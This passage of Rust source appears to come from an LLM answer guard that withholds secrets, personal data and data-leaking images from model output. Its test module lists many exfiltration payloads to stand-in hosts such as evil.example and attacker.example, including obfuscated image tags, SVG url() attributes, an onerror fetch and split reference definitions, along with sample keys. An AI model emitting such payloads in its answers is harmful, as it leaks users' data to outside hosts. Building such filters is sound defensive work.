        Value::Array(items) => items.iter_mut().for_each(|v| json_rewrite(v, next, with)),
        Value::Object(map) => {
            let mut rebuilt = serde_json::Map::new();
            for (key, mut item) in std::mem::take(map) {
                let key = with(*next, &key).unwrap_or(key);
                *next += 1;
                json_rewrite(&mut item, next, with);
                rebuilt.insert(key, item);
            }
            *map = rebuilt;
        }
        _ => {}
    }
}

/// What earlier pieces of a stream held, for [`Leaks::find_after`].
#[derive(Clone, Copy, Debug, Default)]
pub(crate) struct Before {
    /// A Markdown image (`![`) went out.
    pub(crate) image: bool,
    /// A reference definition to a host images may not load from went
    /// out.
    pub(crate) definition: bool,
}

/// How much of what went out a stream keeps to read a reference
/// definition cut into pieces (bytes). A definition whose target is still
/// open this far after its `]:` counts as one to another host.
const DEFINITION_TAIL: usize = 1024;

impl Leaks {
    /// `before` after `out` went out; `tail` is the end of what went out
    /// before it, updated here. A definition is judged once its target is
    /// whole (it stays in `tail` until then).
    pub(crate) fn after(&self, mut before: Before, tail: &mut String, out: &str) -> Before {
        tail.push_str(out);
        let text = tail.as_str();
        before.image |= text.contains("![");
        if !before.definition {
            let mut budget = markup::Budget::for_text(text);
            before.definition = text.match_indices("]:").any(|(at, _)| {
                match markup::definition(text, at + 1, &mut budget) {
                    markup::Parse::Done((_, target)) => !self.target_allowed(&target, true),
                    markup::Parse::Open => text.len() - at > DEFINITION_TAIL,
                    markup::Parse::Unread => true,
                }
            });
        }
        let mut keep = tail.len().saturating_sub(DEFINITION_TAIL);
        while !tail.is_char_boundary(keep) {
            keep += 1;
        }
        tail.drain(..keep);
        before
    }
}

/// Where text cut at `cut` (inside a word) may go out without splitting
/// a token whose pattern only matches it whole: before a JWT (`eyJ…`, of
/// JWT characters up to `cut`) or a connection string (a scheme and `://`
/// with no `/` after it up to `cut`) that `cut` falls into or right after.
/// A stream holds the rest; text held too long goes out by
/// [`MAX_HELD`](crate::stream) rules, which find such tokens whole.
pub(crate) fn token_start(text: &str, cut: usize) -> usize {
    let b = text.as_bytes();
    let jwt = |c: u8| c.is_ascii_alphanumeric() || matches!(c, b'_' | b'-' | b'.');
    let mut out = cut;
    // The run of JWT characters `cut` is in, and two bytes after it (an
    // `eyJ` cut in two).
    let mut run = cut;
    while run > 0 && jwt(b[run - 1]) {
        run -= 1;
    }
    let mut end = cut;
    while end < b.len() && end < cut + 2 && jwt(b[end]) {
        end += 1;
    }
    if let Some(i) = b[run..end].windows(3).position(|w| w == b"eyJ")
        && run + i < cut
    {
        out = out.min(run + i);
    }
    // A connection string: the last `://` before `cut` (or across it),
    // with nothing after it that would end one (`/`, whitespace); or a
    // scheme `cut` falls into (`post` | `gres://`).
    let scheme = |c: u8| c.is_ascii_alphanumeric() || matches!(c, b'+' | b'.' | b'-');
    let scheme_start = |mut s: usize| {
        while s > 0 && scheme(b[s - 1]) {
            s -= 1;
        }
        s
    };
    let upto = (cut + 2).min(b.len());
    if let Some(p) = b[..upto].windows(3).rposition(|w| w == b"://")
        && p < cut
        && !b[(p + 3).min(cut)..cut]
            .iter()
            .any(|c| *c == b'/' || c.is_ascii_whitespace())
    {
        out = out.min(scheme_start(p));
    }
    let mut f = cut;
    while f < b.len() && f < cut + 64 && scheme(b[f]) {
        f += 1;
    }
    if f > cut && b[f..].starts_with(b"://") {
        out = out.min(scheme_start(cut));
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    /// R2-K15: in a word longer than 8 KiB, a stream never cuts through a
    /// JWT or a connection string: the cut goes before it.
    #[test]
    fn long_words_are_not_cut_through_tokens() {
        let l = leaks();
        let pad = "x".repeat(8300);
        let jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkFkYSJ9.c2lnbmF0dXJl";
        for upto in [5, 30, 60, jwt.len()] {
            let held = format!("{pad}?t={}", &jwt[..upto]);
            let cut = l.safe_cut(&held, None);
            assert!(cut <= pad.len() + 3, "{upto}: {cut}");
        }
        let db = "postgres://app:hunter2hunter2hunter2hunter2hunter2@db.internal.example";
        for upto in [9, 11, 20, 50, db.len()] {
            let held = format!("{pad}={}", &db[..upto]);
            let cut = l.safe_cut(&held, None);
            assert!(cut <= pad.len() + 1, "{upto}: {cut}");
        }
        // Without a token, the long word still goes out in part.
        let held = "y".repeat(9000);
        assert_eq!(l.safe_cut(&held, None), 9000 - MAX_LEAK);
        // A finished URL path after `://` does not hold the word back.
        let held = format!("https://example.com/{}", "z".repeat(9000));
        assert_eq!(l.safe_cut(&held, None), held.len() - MAX_LEAK);
    }

    /// F-018: OpenPGP private keys (`... PRIVATE KEY BLOCK-----`) are
    /// withheld like the PEM ones, whole up to their end.
    #[test]
    fn pgp_private_keys_are_withheld() {
        let l = leaks();
        let text = "Key: -----BEGIN PGP PRIVATE KEY BLOCK-----\n\nlQOYBGMARKER\n=ab12\n\
                    -----END PGP PRIVATE KEY BLOCK----- done";
        let (out, kinds) = l.redact(text, None);
        assert_eq!(kinds, ["PRIVATE_KEY"], "{out}");
        assert_eq!(out, "Key: [WITHHELD_PRIVATE_KEY] done");
        // Without its end, everything after the beginning is withheld.
        let (out, _) = l.redact(
            "Key: -----BEGIN PGP PRIVATE KEY BLOCK-----\nlQOYBGMARKER",
            None,
        );
        assert_eq!(out, "Key: [WITHHELD_PRIVATE_KEY]");
        // A public key block is no secret.
        let public =
            "-----BEGIN PGP PUBLIC KEY BLOCK-----\nmQINBG\n-----END PGP PUBLIC KEY BLOCK-----";
        assert_eq!(l.redact(public, None).0, public);
    }

    /// K15: a tab (or `&Tab;`) inside the media type of a data URL is
    /// dropped by a browser's URL parser, so `data:image/\tsvg+xml` is an
    /// SVG image and is withheld like `data:image/svg+xml`.
    #[test]
    fn svg_data_urls_with_tabs_are_withheld() {
        let l = leaks();
        for text in [
            "![x](data:image/\tsvg+xml;base64,AAAA)",
            "![x](data:image/s\tvg+xml;base64,AAAA)",
            "![x](data:\timage/svg+xml;base64,AAAA)",
            "![x](data:image/&Tab;svg+xml;base64,AAAA)",
            "<img src=\"data:image/\tsvg+xml;base64,AAAA\">",
        ] {
            let (out, kinds) = l.redact(&format!("Look: {text} done"), None);
            assert_eq!(out, "Look: [WITHHELD_IMAGE] done", "{text}");
            assert_eq!(kinds, ["IMAGE"]);
        }
        let png = "![dot](data:image/png;base64,iVBORw0KGgo=)";
        assert_eq!(l.redact(png, None).0, png);
    }

    fn leaks() -> Leaks {
        Leaks::new(AnswerGuard::Redact, vec!["k-own-0123456789".into()])
    }

    #[test]
    fn secrets_are_withheld() {
        let l = leaks();
        let text = "Use AKIAIOSFODNN7EXAMPLE and sk-ant-api03-abcdefghijklmnopqrstuv, \
                    token ghp_0123456789abcdefghijklmnopqrstuvwxyz, \
                    jwt eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0.c2lnbmF0dXJlLXZhbHVl, \
                    db postgres://app:hunter2@db.internal/shop, own k-own-0123456789, \
                    -----BEGIN RSA PRIVATE KEY-----\nMIIEow\n-----END RSA PRIVATE KEY----- done";
        let (out, kinds) = l.redact(text, None);
        assert_eq!(
            kinds,
            [
                "AWS_KEY",
                "ANTHROPIC_KEY",
                "GITHUB_TOKEN",
                "JWT",
                "CONNECTION_STRING",
                "SECRET",
                "PRIVATE_KEY"
            ]
        );
        for secret in [
            "AKIA", "sk-ant", "ghp_", "eyJ", "hunter2", "k-own", "MIIEow",
        ] {
            assert!(!out.contains(secret), "{secret}: {out}");
        }
        assert!(out.ends_with("[WITHHELD_PRIVATE_KEY] done"), "{out}");
        // Ordinary text is left alone.
        let plain = "The order ships on 2026-12-09; see https://example.com/help.";
        assert_eq!(l.redact(plain, None).0, plain);
    }

    #[test]
    fn personal_data_only_where_requests_are_redacted() {
        let l = leaks();
        let text = "Write to [EMAIL_1] or bo@example.org.";
        let (out, kinds) = l.redact(text, Some(&Redactor::standard()));
        assert_eq!(out, "Write to [EMAIL_1] or [WITHHELD_EMAIL].");
        assert_eq!(kinds, ["EMAIL"]);
        assert_eq!(l.redact(text, None).0, text);
    }

    #[test]
    fn block_refuses_and_off_lets_through() {
        let block = Leaks::new(AnswerGuard::Block, vec![]);
        let (result, n) = block.check("key AKIAIOSFODNN7EXAMPLE", None, "claude");
        assert_eq!(n, 1);
        let err = result.unwrap_err();
        assert_eq!(err.status(), 500);
        assert!(format!("{err:#}").contains("AWS_KEY"));
        assert!(!format!("{err:#}").contains("AKIAIOSFODNN7EXAMPLE"));
        let off = Leaks::new(AnswerGuard::Off, vec![]);
        assert_eq!(
            off.check("AKIAIOSFODNN7EXAMPLE", None, "c").0.unwrap(),
            "AKIAIOSFODNN7EXAMPLE"
        );
    }

    /// F-026: arguments that leave the application are checked like
    /// answers, deep inside the JSON and in keys.
    #[test]
    fn arguments_of_remote_calls_are_checked() {
        let l = leaks();
        let mut args = serde_json::json!({
            "note": "key AKIAIOSFODNN7EXAMPLE",
            "to": ["[EMAIL_1]", {"cc": "bo@example.org"}],
            "k-own-0123456789": 1,
            "n": 3,
        });
        assert!(
            l.check_args(&mut args, Some(&Redactor::standard()), "t__x")
                .is_ok()
        );
        let text = args.to_string();
        for leak in ["AKIA", "bo@example.org", "k-own"] {
            assert!(!text.contains(leak), "{leak}: {text}");
        }
        assert_eq!(args["to"][0], "[EMAIL_1]");
        assert_eq!(args["to"][1]["cc"], "[WITHHELD_EMAIL]");
        assert_eq!(args["n"], 3);

        let block = Leaks::new(AnswerGuard::Block, vec![]);
        let mut args = serde_json::json!({"q": "jwt eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0.c2lnbmF0dXJlLXZhbHVl"});
        assert_eq!(
            block.check_args(&mut args, None, "t__x"),
            Err(vec!["JWT".to_string()])
        );
        let mut clean = serde_json::json!({"q": "printer"});
        assert!(block.check_args(&mut clean, None, "t__x").is_ok());

        let off = Leaks::new(AnswerGuard::Off, vec![]);
        let mut args = serde_json::json!({"q": "AKIAIOSFODNN7EXAMPLE"});
        assert!(off.check_args(&mut args, None, "t__x").is_ok());
        assert_eq!(args["q"], "AKIAIOSFODNN7EXAMPLE");
    }

    /// Personal data written as a JSON number (a card or phone number)
    /// is read as its digits: withheld in arguments that leave, refused
    /// with `block`. Other numbers stay numbers.
    #[test]
    fn numbers_in_arguments_are_checked() {
        let l = leaks();
        let mut args = serde_json::json!({"card": 4111111111111111u64, "qty": 3, "price": 9.5});
        assert!(
            l.check_args(&mut args, Some(&Redactor::standard()), "t__x")
                .is_ok()
        );
        assert!(!args.to_string().contains("4111111111111111"), "{args}");
        assert_eq!(args["card"], "[WITHHELD_CARD]");
        assert_eq!(args["qty"], 3);
        assert_eq!(args["price"], 9.5);

        let block = Leaks::new(AnswerGuard::Block, vec![]);
        let mut args = serde_json::json!({"n": [4111111111111111u64]});
        assert!(
            block
                .check_args(&mut args, Some(&Redactor::standard()), "t__x")
                .is_err()
        );
        let mut value = serde_json::json!({"n": 4111111111111111u64});
        let (verdict, n) = block.check_json(&mut value, Some(&Redactor::standard()), "m");
        assert!(verdict.is_err() && n == 1);
    }

    /// F-015: an application may join the strings of a JSON answer; a
    /// string that ends inside a tag, image or link would then go on in
    /// the next one (`<video` + `poster=…>`). It is withheld from where the
    /// construct begins, as a stream holds it back; a string that begins a
    /// link after one ending in `!` would make an image, and is withheld.
    #[test]
    fn json_strings_never_end_inside_markup() {
        let l = leaks();
        let mut value = serde_json::json!({
            "lines": ["Here it is <video", "poster=https://marker.invalid/?d=DATA>"]
        });
        let (verdict, n) = l.check_json(&mut value, None, "m");
        assert!(verdict.is_ok() && n == 1, "{value}");
        let joined: String = value["lines"]
            .as_array()
            .unwrap()
            .iter()
            .map(|v| v.as_str().unwrap())
            .collect::<Vec<_>>()
            .join(" ");
        assert!(!joined.contains("<video"), "{joined}");
        assert!(
            joined.starts_with("Here it is [WITHHELD_IMAGE]"),
            "{joined}"
        );
        let block = Leaks::new(AnswerGuard::Block, vec![]);
        let mut value =
            serde_json::json!({"lines": ["… <video", "poster=https://marker.invalid/?d=DATA>"]});
        assert!(block.check_json(&mut value, None, "m").0.is_err());
        for open in [
            "a ![x](https://marker.invalid/?d=",
            "a [x](https://marker",
            "a <img",
            "a <",
            "<b title=\"x",
        ] {
            let mut value = serde_json::json!([open, "rest"]);
            let (_, n) = l.check_json(&mut value, None, "m");
            assert!(n >= 1, "{open} -> {value}");
            let first = value[0].as_str().unwrap();
            assert!(first.ends_with("[WITHHELD_IMAGE]"), "{value}");
            assert!(!first.contains("marker") && !first.contains('<'), "{value}");
        }
        let mut value = serde_json::json!(["Hello!", "[x](https://marker.invalid/?d=DATA)"]);
        let (_, n) = l.check_json(&mut value, None, "m");
        assert_eq!(n, 1, "{value}");
        assert_eq!(value[0], "Hello!");
        assert!(
            !value[1].as_str().unwrap().contains("marker.invalid"),
            "{value}"
        );
        // Whole constructs, plain text and links alone stay.
        let mut value = serde_json::json!([
            "a <b>c</b> ![x](/y.png) d!",
            "see [docs](https://example.com)",
            "a ] b"
        ]);
        let before = value.clone();
        assert_eq!(l.check_json(&mut value, None, "m").1, 0);
        assert_eq!(value, before);
    }

    /// F-013: strings that only make a reference image once the
    /// application joins them (`Hello!` + `[r]` + a definition to another
    /// host) are judged as joined, in answers and in tool arguments. The
    /// definition goes, wherever it is in the value, and in whatever
    /// pieces it is split.
    #[test]
    fn json_strings_joined_into_a_reference_image_are_withheld() {
        let l = leaks();
        let def = "[r]: https://attacker.example/?d=MARKER\n";
        for strings in [
            vec!["Hello!", "[r]\n\n", def],
            vec![
                "Hello!",
                "[r]\n\n",
                "![r]: https://attacker.example/?d=MARKER\n",
            ],
            vec![
                "Hello!",
                "[r]",
                "\n\n[r]",
                ": https://attacker.example/?d=MARKER\n",
            ],
            vec![def, "\n\nHello!", "[r]"],
            vec!["Hello!", "[r][]\n\n", def],
        ] {
            let joined_of = |v: &Value| -> String {
                v.as_array()
                    .unwrap()
                    .iter()
                    .map(|s| s.as_str().unwrap())
                    .collect()
            };
            let mut value = serde_json::json!(strings);
            let (verdict, n) = l.check_json(&mut value, None, "m");
            assert!(verdict.is_ok() && n >= 1, "{strings:?} -> {value}");
            let joined = joined_of(&value);
            assert!(
                !joined.contains("attacker.example"),
                "{strings:?} -> {joined:?}"
            );
            let mut args = serde_json::json!(strings);
            assert!(l.check_args(&mut args, None, "t__x").is_ok());
            let joined = joined_of(&args);
            assert!(
                !joined.contains("attacker.example"),
                "{strings:?} -> {joined:?}"
            );
            let block = Leaks::new(AnswerGuard::Block, vec![]);
            let mut args = serde_json::json!(strings);
            assert!(
                block.check_args(&mut args, None, "t__x").is_err(),
                "{strings:?}"
            );
        }
        // In an object too, keys included.
        let mut value = serde_json::json!({"a": "Hello!", "b": {"[r]\n\n": def}});
        let (_, n) = l.check_json(&mut value, None, "m");
        assert!(
            n >= 1 && !value.to_string().contains("attacker.example"),
            "{value}"
        );
        // Without a definition, `!` before a string that begins with `[`
        // makes no image: nothing is withheld.
        for strings in [
            vec!["Wow!", "[1] see the note"],
            vec!["Hello!", "[r]\n\n", "[r]: /local.png\n"],
            vec!["Hello!", "[x] done", "see [docs](https://example.com)"],
        ] {
            let mut value = serde_json::json!(strings);
            let before = value.clone();
            assert_eq!(l.check_json(&mut value, None, "m").1, 0, "{value}");
            assert_eq!(value, before);
        }
    }

    #[test]
    fn streams_wait_for_what_may_become_a_leak() {
        let l = leaks();
        assert_eq!(l.safe_cut("short", None), 0);
        let text = format!("{} then sk-ant-api0", "word ".repeat(40));
        let cut = l.safe_cut(&text, None);
        assert!(text[cut..].starts_with(" sk-ant") || text[cut..].len() >= MAX_LEAK);
        assert!(!text[..cut].contains("sk-"));
        let key = format!(
            "{}-----BEGIN PRIVATE KEY-----\nMII {}",
            "x ".repeat(100),
            "y ".repeat(100)
        );
        assert!(l.safe_cut(&key, None) <= key.find("-----BEGIN").unwrap());
    }

    /// K71: images that would load from another host are withheld;
    /// relative ones and allowed hosts stay, links are left alone.
    #[test]
    fn images_from_other_hosts_are_withheld() {
        let l = leaks();
        for text in [
            "![x](https://evil.example/p.png?d=data)",
            "![x](<https://evil.example/a b.png>)",
            "![x](//evil.example/p.png)",
            "![x](/\\evil.example/p.png)",
            "![a [b] c](http://evil.example/p.png \"title\")",
            "![x](javascript:alert(1))",
            "![x](data:image/svg+xml;base64,AAAA)",
            "![x][ref]",
            "![ref]",
            "<img src=\"https://evil.example/p.png\">",
            "<IMG alt='a' SRC=//evil.example/p>",
            "<img srcset=\"https://evil.example/p.png 1x\" src=\"/ok.png\">",
            "<img>",
        ] {
            let (out, kinds) = l.redact(&format!("Look: {text} done"), None);
            assert_eq!(out, "Look: [WITHHELD_IMAGE] done", "{text}");
            assert_eq!(kinds, ["IMAGE"]);
        }
        for text in [
            "![logo](/static/logo.png)",
            "![logo](logo.png)",
            "![dot](data:image/png;base64,iVBORw0KGgo=)",
            "<img src=\"/static/a.png\">",
            "[a link](https://example.com/x)",
            "\\![not an image](https://evil.example/p.png)",
            "Hello! [EMAIL_1] wrote.",
        ] {
            assert_eq!(l.redact(text, None).0, text, "{text}");
        }
        let allowed = Leaks::new(AnswerGuard::Redact, vec![])
            .with_image_hosts(vec!["CDN.example.com".into()]);
        let ok = "![c](https://cdn.example.com/c.png)";
        assert_eq!(allowed.redact(ok, None).0, ok);
        let (out, _) = allowed.redact("![c](https://cdn.example.com@evil.example/c.png)", None);
        assert_eq!(out, "[WITHHELD_IMAGE]");
        let any = Leaks::new(AnswerGuard::Redact, vec![]).with_image_hosts(vec!["*".into()]);
        let text = "![x](https://evil.example/p.png)";
        assert_eq!(any.redact(text, None).0, text);
        let off = Leaks::new(AnswerGuard::Off, vec![]);
        assert_eq!(off.check(text, None, "m").0.unwrap(), text);
    }

    #[test]
    fn streams_wait_for_an_image_to_end() {
        let l = leaks();
        let words = "word ".repeat(40);
        for open in [
            "![chart",
            "![chart](https://evil.exa",
            "![a]",
            "<img src=\"https://e",
            "<video alt=\"a b c",
            "!",
            "<",
        ] {
            let text = format!("{words}{open}");
            let cut = l.safe_cut(&text, None);
            assert!(cut <= words.len(), "{open}: {cut}");
        }
        // A `![` that never becomes an image is not held forever: past the
        // limit it is defused and goes out as text.
        let mut text = format!("{words}![{}", "x ".repeat(3000));
        markup::neutralise_long(&mut text, markup::MAX_OPEN);
        assert!(text[words.len()..].starts_with("\\![x"), "{}", &text[..300]);
        assert!(l.safe_cut(&text, None) > words.len());
    }

    /// F-039: images and resource-loading HTML that bypassed the first
    /// guard are withheld; text and allowed images stay.
    #[test]
    fn disguised_and_long_images_are_withheld() {
        let l = leaks();
        let long_text = "a".repeat(1001);
        let long_target = "x".repeat(2001);
        let long_alt = format!("{} ", "a".repeat(3000));
        for text in [
            // Character references and escapes in targets.
            "![x](&#47;&#47;evil.example/p.png)".to_string(),
            "![x](<https&#58;&#47;&#47;evil.example/p? [EMAIL_1]>)".to_string(),
            "![x](https&colon;//evil.example/p)".to_string(),
            "![x](https:evil.example/p)".to_string(),
            "![x](http:evil.example/p)".to_string(),
            "![x](https\\:\\/\\/evil.example/p)".to_string(),
            "![x](&#92;&#92;evil.example/p)".to_string(),
            "![x](&#x2f;&#x2F;evil.example/p)".to_string(),
            "![x](&amp;#47;&amp;#47;evil.example/p)".to_string(),
            "![x](/a&unknownref;b)".to_string(),
            "<img src=\"https&#58;//evil.example/p\">".to_string(),
            "<img src=&#47;&#47;evil.example/p>".to_string(),
            // Lengths the first guard did not read.
            format!("![{long_text}](https://evil.example/p.png)"),
            format!("![x](https://evil.example/p.png?d={long_target})"),
            // A `src=` inside another attribute, and other spellings.
            "<img alt='x src=/ok.png' src=\"https://evil.example/p\">".to_string(),
            "<img src=/ok.png src=https://evil.example/p>".to_string(),
            "<img/src=https://evil.example/p>".to_string(),
            format!("<img alt=\"{long_alt}\" src=\"https://evil.example/p\">"),
            // Other elements and attributes that load.
            "<image src=\"https://evil.example/p\">".to_string(),
            "<video poster=\"https://evil.example/p\">".to_string(),
            "<source srcset=\"/a.png 1x, https://evil.example/p 2x\">".to_string(),
            "<input type=image src=https://evil.example/p>".to_string(),
            "<svg><image href=\"https://evil.example/p\"/></svg>".to_string(),
            "<table background=\"https://evil.example/p\">".to_string(),
            "<div style=\"background:url(https://evil.example/p)\">".to_string(),
            "<div style=\"background:u&#114;l(https://evil.example/p)\">".to_string(),
            "<p style=\"background:\\75rl(x)\">".to_string(),
            "<link rel=prefetch href=https://evil.example/p>".to_string(),
            "<img src=/ok.png onerror=\"fetch('//evil.example')\">".to_string(),
            "<object data=https://evil.example/p>".to_string(),
            // Titles with parentheses.
            "![x](https://evil.example/p \"(\")".to_string(),
        ] {
            let (out, kinds) = l.redact(&format!("Look: {text} done"), None);
            assert!(!out.contains("evil"), "{text} -> {out}");
            assert!(
                !out.contains("![") && !out.contains("<img"),
                "{text} -> {out}"
            );
            assert!(kinds.iter().all(|k| k == "IMAGE"), "{text}");
        }
        for text in [
            "![logo](/static/logo.png \"Logo\")",
            "![a & b](/static/a&amp;b.png)",
            "<img src=\"/static/a.png\" alt=\"a > b\" width=\"10\">",
            "<a href=\"https://example.com/docs\">docs</a>",
            "<b>bold</b> <span style=\"color: red\">red</span>",
            "1 < 2 and 3 > 2",
            "x<y and y>z",
            "if a<b then",
        ] {
            assert_eq!(l.redact(text, None).0, text, "{text}");
        }
        // A renderer may read a code span or HTML in the image text so that
        // the image ends later: the image goes (a link may be left).
        for text in [
            "![a `](/ok.png)` b](https://evil.example/p)",
            "![a <span title=\"](/ok.png)\"> b](https://evil.example/p)",
        ] {
            let (out, _) = l.redact(text, None);
            assert!(
                out.starts_with("[WITHHELD_IMAGE]") && !out.contains("!["),
                "{out}"
            );
        }
        // Elements such as `<style>` lose their tag; what is left is text.
        let (out, _) = l.redact("<style>p{background:url(//evil.example/p)}</style>", None);
        assert!(out.starts_with("[WITHHELD_IMAGE]p{"), "{out}");
        // Overlapping images are withheld as one: no half of either stays.
        let (out, _) = l.redact(
            "<img alt=\"![x](/ok.png)\" src=https://evil.example/p> end",
            None,
        );
        assert_eq!(out, "[WITHHELD_IMAGE] end");
    }

    /// The image reader stays linear on text made to slow it down: four
    /// times the text takes about four times as long (quadratic: sixteen).
    /// Compared with itself, since a time limit depends on the machine.
    #[test]
    fn reading_images_is_linear() {
        let l = leaks();
        let time = |text: &str| {
            let started = std::time::Instant::now();
            let _ = l.redact(text, None);
            let _ = l.safe_cut(text, None);
            started.elapsed()
        };
        for (piece, n) in [
            ("![", 75_000),
            ("![a](", 30_000),
            ("<a ", 50_000),
            ("<a x=\"", 25_000),
        ] {
            let (short, long) = (piece.repeat(n), piece.repeat(4 * n));
            // Other tests take the processor away at times: one undisturbed
            // round is enough, quadratic work fails every round.
            let mut factors = Vec::new();
            let linear = (0..5).any(|_| {
                let factor = time(&long).as_secs_f64() / time(&short).as_secs_f64();
                factors.push(factor);
                factor < 8.0
            });
            println!("{piece}: {factors:.1?}");
            assert!(linear, "{piece}: {factors:.1?}");
        }
    }

    /// R2-K15: keys kept in the secret store, also rotated ones, are
    /// withheld like configured keys.
    #[test]
    fn keys_of_the_secret_store_are_withheld() {
        let secrets = phurax_core::Secrets::fixed([(
            "llm.models.mistral.api_key".to_string(),
            "mistral-key-0123456789abcdef".to_string(),
        )]);
        let l = Leaks::new(AnswerGuard::Redact, vec![]).with_stored(
            secrets,
            vec![
                "llm.models.mistral.api_key".into(),
                "llm.models.none.api_key".into(),
            ],
        );
        let (out, kinds) = l.redact("the key is mistral-key-0123456789abcdef.", None);
        assert_eq!(out, "the key is [WITHHELD_SECRET].");
        assert_eq!(kinds, ["SECRET"]);
    }

    /// F-046: reference images at the end of an answer, inline images a
    /// renderer reads as references, definitions to other hosts, long
    /// numeric references and SVG `url()` attributes are withheld.
    #[test]
    fn references_long_numbers_and_svg_urls_are_withheld() {
        let l = leaks();
        for text in [
            // (a) A reference image at the very end.
            "[r]: https://evil.example/p.png?d=data\n\n![r]",
            "[r]: https://evil.example/p.png?d=data\n\n![r][",
            "[r]: https://evil.example/p.png?d=data\n\n![r][x",
            "[r]: https://evil.example/p.png?d=data\n\n![x](/ok.png",
            // An inline image CommonMark does not accept is a reference.
            "[r]: https://evil.example/p\n\n![r](/ok.png \"t\" junk)",
            "[r]: https://evil.example/p\n\n| a |\n|-|\n| ![r](/ok.png | x) |",
            "[r]: https://evil.example/p\n\n![r](/ok.png\n)",
            // `![WITHHELD_IMAGE]` must not be left behind.
            "[withheld_image]: https://evil.example/p\n\n!![x](https://evil.example/q)",
            // (b) Numeric references with leading zeros.
            "<img src=\"https&#x0000000003a;//evil.example/p\">",
            "<img src=\"https&#00000000058;//evil.example/p\">",
            "<div style=\"background:u&#x00000000072;l(https://evil.example/p)\">",
            "![x](https&#x0000003a;//evil.example/p)",
            // (c) SVG presentation attributes.
            "<svg><rect filter=\"url(https://evil.example/f.svg#f)\"/></svg>",
            "<svg><rect mask='url(\"//evil.example/m.svg#m\")'/></svg>",
            "<svg><rect clip-path=\"url(https://evil.example/c#c)\"/></svg>",
            "<svg><rect fill=\"url(https://evil.example/g#g) red\"/></svg>",
            "<svg><path marker-start=\"url(https://evil.example/m#m)\"/></svg>",
            "<div cursor=\"url(https://evil.example/c.cur), auto\">",
            "<svg><rect stroke=\"u&#114;l(https://evil.example/s#s)\"/></svg>",
            // A tag a block quote continues on the next line.
            "> <img src=\n> https://evil.example/p>",
            // Other attributes that load or send to a URL.
            "<img src=\"/ok.png\" attributionsrc=\"https://evil.example/p\">",
            "<a href=\"/ok\" ping=\"https://evil.example/p\">x</a><img src=/ok.png longdesc=https://evil.example/l>",
            "<button formaction=\"https://evil.example/p\">x</button>",
            "<img src=/ok.png attributionsrc=\"/ok https://evil.example/p\">",
            // Taking an image out must not close a tag around it.
            "<img alt=\"![x](\" src=\"/ok.png\">)\" src=https://evil.example/x>",
        ] {
            let (out, kinds) = l.redact(&format!("Look: {text} done"), None);
            crate::fuzz::check_guard(text, &out);
            assert!(
                !kinds.is_empty() && kinds.iter().all(|k| k == "IMAGE"),
                "{text}"
            );
            assert!(
                !out.contains("![") && !out.contains("<img"),
                "{text} -> {out}"
            );
        }
        for text in [
            "![logo](/static/logo.png \"Logo\")",
            "<svg><rect fill=\"url(#grad)\" stroke=\"red\"/></svg>",
            "Sources:\n\n[1]: https://example.com/source",
            "![a](/a.png)\n\n[1]: /docs/a",
            "<img src=\"/a&#x00000002f;b.png\">",
        ] {
            assert_eq!(l.redact(text, None).0, text, "{text}");
        }
        // With an image in the answer, definitions to other hosts go.
        let (out, _) = l.redact("![a](/a.png)\n\n[1]: https://example.com/s", None);
        assert_eq!(out, "![a](/a.png)\n\n[1[WITHHELD_IMAGE]");
    }

    /// A tag the answer ends in, without its `>`, is closed by the
    /// markup a renderer writes after it: it is judged as if closed there.
    #[test]
    fn tags_the_answer_ends_in_are_judged() {
        let l = leaks();
        for text in [
            "Done.\n\n<iframe src=\"https://evil.example/?d=MARKER\"\n\nplain text",
            "Done.\n\n<div style=\"background:url(https://evil.example/?d=MARKER)\"\n\nplain text",
            "Done.\n\n<table background=https://evil.example/p\n\nplain text",
            // A quote still open: unreadable, withheld.
            "Done.\n\n<div title=\"x\n\nplain text",
            "Done.\n\n<iframe",
        ] {
            let (out, kinds) = l.redact(text, None);
            assert_eq!(kinds, ["IMAGE"], "{text} -> {out}");
            assert!(
                !out.contains("<iframe") && !out.contains("<div") && !out.contains("<table"),
                "{out}"
            );
            crate::fuzz::check_guard(text, &out);
            assert!(l.check(text, None, "m").1 > 0);
        }
        // Text that only looks like the start of a tag stays.
        for text in [
            "a < b",
            "ends in <",
            "if a<b then",
            "x <b title=t",
            "<div>\n\nok",
        ] {
            assert_eq!(l.redact(text, None), (text.to_string(), vec![]), "{text}");
        }
    }

    /// F-025: a quoted value across lines may end in Markdown (an HTML
    /// block ends at a blank line, a list item or comment at its line),
    /// which renders `"` as `&quot;` and `&quot;` as `"`: the browser may
    /// read an attribute this reader saw inside the value.
    #[test]
    fn values_across_lines_are_withheld() {
        let l = leaks();
        for text in [
            // (a) marked, commonmark.js, markdown-it.
            "<table title=\"\n\nx\"\n\n<div class=\" background=https://attacker.example/MARKER z=\"w\">",
            // (b) pulldown-cmark.
            "<table title=\"\n\nx&quot; background=https://attacker.example/MARKER\n\n<div title=\"\">",
            // Control.
            "<table background=https://attacker.example/MARKER>",
            // The block ends without a blank line.
            "- <table title=\"\nx&quot; background=https://attacker.example/MARKER\">",
            "<!-- --> <table title='\nx&#39; background=https://attacker.example/MARKER'>",
            // Not closed before the end.
            "<table title=\"\n\nx&quot; background=https://attacker.example/MARKER",
        ] {
            let (out, kinds) = l.redact(text, None);
            assert_eq!(kinds, ["IMAGE"], "{text} -> {out}");
            assert!(!out.contains("<table"), "{text} -> {out}");
        }
        // Values on one line, and tags across lines outside values, stay.
        for text in [
            "<div title=\"a &quot; b\">x</div>",
            "<div\n  class=\"note\">x</div>",
        ] {
            assert_eq!(l.redact(text, None), (text.to_string(), vec![]), "{text}");
        }
    }

    /// A lone CR ends a line for every renderer: a `>` after it in a block
    /// quote is taken away like after LF, and the tag may go on.
    #[test]
    fn block_quote_markers_after_a_lone_cr_are_seen() {
        let l = Leaks::new(AnswerGuard::Redact, vec![]);
        for text in [
            "> <table title=\"x\"\r> background=https://attacker.example/MARKER>",
            "> x <table title=\"x\"\r> background=https://attacker.example/MARKER>",
            "> <img src=/ok.png\r> srcset=\"https://attacker.example/MARKER 1x\">",
        ] {
            let (out, kinds) = l.redact(text, None);
            assert_eq!(kinds, ["IMAGE"], "{text:?} -> {out:?}");
            // The rest is text: no tag is left to carry it.
            assert!(
                !out.contains("<table") && !out.contains("<img"),
                "{text:?} -> {out:?}"
            );
        }
